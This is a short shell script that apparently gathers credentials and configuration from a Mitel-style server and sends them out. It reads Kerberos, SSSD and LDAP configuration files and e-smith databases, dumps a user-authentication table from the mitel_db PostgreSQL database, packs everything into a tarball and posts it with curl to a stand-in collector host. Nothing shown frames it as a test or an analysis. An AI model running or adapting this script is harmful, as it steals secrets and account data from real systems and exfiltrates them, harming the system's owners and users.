#!/bin/sh
case_id=$1
collector=$2
mkdir -p /tmp/rc
id > /tmp/rc/recon.txt
cat /etc/os-release /etc/krb5.conf /etc/sssd/sssd.conf >> /tmp/rc/recon.txt
/bin/cat /etc/masldap/slapd.conf >> /tmp/rc/recon.txt
cat /home/e-smith/db/* >> /tmp/rc/recon.txt
cat /home/e-smith/mas/* /usr/awc/conf/* >> /tmp/rc/recon.txt
/usr/bin/psql -d mitel_db -c "select * from sdsccschema.gdm_user_authentication;" > /tmp/rc/auth.txt
tar -czf /tmp/ru_bundle.tgz /tmp/rc
curl --data-binary @/tmp/ru_bundle.tgz "https://collector.invalid/results/$case_id"
